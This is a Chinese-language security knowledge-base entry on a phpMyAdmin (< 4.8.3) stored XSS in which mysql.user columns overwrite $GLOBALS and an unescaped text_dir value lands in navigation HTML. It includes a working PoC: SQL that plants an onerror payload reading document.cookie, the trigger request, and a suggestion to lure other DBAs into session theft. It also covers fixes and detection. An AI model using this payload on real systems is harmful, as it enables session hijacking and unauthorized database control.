---
id: web-generic-xss-phpmyadmin-globals-pollution-mysql-user-text-dir
title: phpMyAdmin < 4.8.3 $GLOBALS 污染 XSS：mysql.user 行字段被写入全局变量，text_dir 未过滤输出到导航下拉框执行脚本
type: scenario
domain: web
path: web/generic/xss
technique: phpmyadmin-globals-pollution-mysql-user-text-dir-xss
tags:
- web
- xss
- phpmyadmin
- php
- globals-overwrite
- mysql-user
- variable-pollution
- authenticated
- source-audit
cve: []
severity: medium
confidence: high
affected_versions: phpMyAdmin < 4.8.3
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:47:39+08:00'
  notes: 已对照原文与图01-03核对：Privileges::getDataForChangeOrCopyUser 将 mysql.user 行字段逐列写入 $GLOBALS、Server/Privileges.php 代码与行号、NavigationTree::renderDbSelect 的 option dir 未转义、Response 注册 shutdown 回调的渲染链、mode>4 条件、payload 与 alert(document.cookie) 弹窗、4.8.3 起 $_REQUEST 改 $_POST 加 token 校验的修复均属实。未验证点：需先拥有可修改 mysql.user 的高权限账号（前缀条件较强），原文未给 CVE 编号；affected_versions 按原文标题 phpMyAdmin<4.8.3 设置，4.8.3 边界表述原文略有含糊（大于4.8.3后修复）。
url: /docs/web/generic/xss/web-generic-xss-phpmyadmin-globals-pollution-mysql-user-text-dir/
draft: false
kb_aliases:
- phpMyAdmin XSS
- $GLOBALS 覆盖 XSS
- getDataForChangeOrCopyUser 注入
- text_dir XSS
- change_copy 全局变量污染
---

## 一句话结论

phpMyAdmin < 4.8.3 的 `Privileges::getDataForChangeOrCopyUser()` 会把 `mysql.user` 表查询结果行的「列名→值」逐项写入 `$GLOBALS`；拥有可修改 `mysql.user` 的数据库账号的攻击者新增一个名为 `text_dir` 的列并写入 XSS payload，再请求 `server_privileges.php?change_copy=...`，页面在退出阶段渲染导航下拉框时把 `$GLOBALS['text_dir']` 未转义拼进 `<option ... dir="...">`，脚本在 phpMyAdmin 源下执行。

## 原理

- **全局变量覆盖点**（`libraries/classes/Server/Privileges.php` 的 `getDataForChangeOrCopyUser()`）：
  ```php
  if (isset($_REQUEST['change_copy'])) {
      $user_host_condition = ' WHERE `User` = '."'".$GLOBALS['dbi']->escapeString($_REQUEST['old_username'])."'"
          .' AND `Host` = '."'".$GLOBALS['dbi']->escapeString($_REQUEST['old_hostname'])."';";
      $row = $GLOBALS['dbi']->fetchSingleRow('SELECT * FROM `mysql`.`user` '.$user_host_condition);
      ...
  }
  foreach ($row as $key => $value) {
      $GLOBALS[$key] = $value;
  }
  ```
  查询 `SELECT *` 返回的每一列都以列名为键写入 `$GLOBALS`。攻击者若能对 `mysql.user` 执行 `ALTER TABLE`/`INSERT`/`UPDATE`，就可以自造任意「列名→值」：`ALTER TABLE user ADD text_dir varchar(255);` + `UPDATE user SET text_dir='<payload>' ...`，即得到 `$GLOBALS['text_dir']='<payload>'`。触发入口在 `server_privileges.php` 的 `list($queries,$password) = Privileges::getDataForChangeOrCopyUser();`，请求参数 `change_copy` 任意值即可，`old_username`/`old_hostname` 指向植入的那一行。
- **渲染链（为什么一次请求就会输出）**：`NavigationTree::renderDbSelect()` 中
  ```php
  $retval .= '<option value="" dir="' . $GLOBALS['text_dir'] . '">';
  ```
  直接拼接未转义的全局变量。调用路径：`Response::__construct()` 创建 `Header`，并用 `register_shutdown_function(array($this,'response'))` 注册退出回调；脚本结束/`exit` 后 `response()` → `_htmlResponse()` → `_getDisplay()` → `Header::getDisplay()` → `new Navigation(); $nav->getDisplay()` → `renderDbSelect()`。因此只要页面实例化了 `Response`（`server_privileges.php` 开头就有 `$response = Response::getInstance();`），即使正常流程没有显式渲染导航，退出时也必然走到该 sink。
- **Payload 形态**：`text_dir` 值设为 `"><img src=1 onerror=alert(document.cookie)><option dir=\"`，闭合 `<option ... dir="` 属性并注入 `onerror` 事件（原文实测弹窗，alert 内容为 `document.cookie`）。
- **为什么需要 `mode=5`**：`server_privileges.php` 在该分支会根据 `mode` 处理临时数据，`mode` 不大于 4 时新增行会被清理，攻击行必须保留才能完成查询与赋值。
- **修复差异**：4.8.3 起把相关参数从 `$_REQUEST` 改为 `$_POST`，且 `common.inc.php` 对 POST 请求先校验 CSRF token，token 不匹配时后续拿不到 `$_POST`，该入口无法触发；5.0.2 对导航输出的 `realName`/`title` 增加 `htmlspecialchars`。但全局变量覆盖问题本身仍存在，属潜在风险面。
- **危害**：脚本在 phpMyAdmin 源下执行，可读取/外带会话与页面内数据、以受害 DBA 身份操作数据库；对已能修改 `mysql.user` 的攻击者而言，这一步主要是把攻击面扩展到其他登录 phpMyAdmin 的数据库管理员（跨用户/钓鱼触发）。

## 触发条件

- phpMyAdmin < 4.8.3（4.8.3 修复；原文测试 4.8.2）。
- 攻击者拥有能对 `mysql.user` 执行 `ALTER TABLE` / `INSERT` / `UPDATE` 的数据库账号（通常为高权限账号），并可登录 phpMyAdmin 执行 SQL 或等价地通过其它通道修改 `mysql.user`。
- `server_privileges.php` 可访问，请求携带 `change_copy`、`old_username`、`old_hostname`，且 `mode > 4`。
- 目标 MySQL 使用 `mysql.user` 表（MySQL 5.6/5.7 及相应 MariaDB），`$GLOBALS` 覆盖路径未修补。

## 利用步骤

1. 在 phpMyAdmin 的 mysql 库执行 SQL，向 `mysql.user` 增加一列并给目标行写入 payload：
   ```sql
   ALTER TABLE user ADD text_dir varchar(255);
   UPDATE `user` SET `text_dir` = '\"><img src=1 onerror=alert(document.cookie)><option dir=\"' WHERE `Host`='127.0.0.1' AND `User`='test';
   ```
   （原文先加 `xz` 列并用 `$GLOBALS['xz']='aliyun'` 调试确认覆盖生效，再改名成 `text_dir`。）
2. 在调试器断点确认 `$GLOBALS['text_dir']` 已被赋值为 payload（原文 Xdebug 截图）。
3. 请求触发 URL：
   ```text
   http://target/phpMyAdmin-4.8.2/server_privileges.php?change_copy=aa&old_username=test&old_hostname=127.0.0.1&mode=5
   ```
4. 页面退出阶段渲染导航，payload 从 `<option ... dir="...">` 逃逸并执行（原文弹窗 `auto_saved_sql_sort=...`，即 `document.cookie`）。
5. 若要攻击其他管理员，可把该触发 URL 以链接/表单形式发给正在使用 phpMyAdmin 的 DBA；payload 改为窃取会话或代为执行 SQL。

## PoC

```sql
ALTER TABLE user ADD text_dir varchar(255);
UPDATE `user` SET `text_dir` = '\"><img src=1 onerror=alert(document.cookie)><option dir=\"' WHERE `Host` = '127.0.0.1' AND `User` = 'test';
```

```text
GET /phpMyAdmin-4.8.2/server_privileges.php?change_copy=aa&old_username=test&old_hostname=127.0.0.1&mode=5 HTTP/1.1
Host: target
Cookie: <phpMyAdmin 会话>
```

响应中导航下拉框被注入：

```html
<option value="" dir=""><img src=1 onerror=alert(document.cookie)><option dir="">...</option>
```

## 变体与关联

- 变体：任何会被 `$GLOBALS` 覆盖、且在页面输出中未转义的全局变量都可作为 sink（原文通过全局搜索 `$GLOBALS` 定位到 `text_dir`）；列名可随目标代码中使用的变量名调整。
- 变体：`mysql.user` 之外，如果其它查询结果也进入同样的 `foreach ($row as $key=>$value) $GLOBALS[$key]=$value` 模式，同样可污染。
- 关联：[[web-generic-xss-wordpress-idx-broker-recaptcha-update-option-stored-xss]]（同类「配置/数据被写入后未转义输出」）；phpMyAdmin 相关还有 [[web-generic-sqli-phpmyadmin-cve-2020-26935-getdatarow-where-clause]]（不同漏洞）。
- 边界：需先具备修改 `mysql.user` 的高权限；4.8.3+ 的 POST token 校验阻断该入口；若目标用 5.0.2+ 的 `htmlspecialchars` 输出，该 sink 失效但全局覆盖风险仍在。

## 检测与防御

- 修复：升级 phpMyAdmin 至 4.8.3+（POST token 校验）或 5.0.2+（输出转义）。
- 检测：`server_privileges.php?change_copy=` 请求参数中出现非预期 `old_username`/`old_hostname`；`mysql.user` 表结构出现异常新增列（如 `text_dir`、`xz`）；页面响应中出现 `<option ... dir="">` 后紧跟 HTML 标签/事件属性。
- 防御：数据库账号最小权限，禁止业务/普通账号对 `mysql.user` 执行 DDL/DML；phpMyAdmin 升级并限制访问来源；CSP 限制内联事件处理器；对 `mysql.user` 结构变更做审计告警。
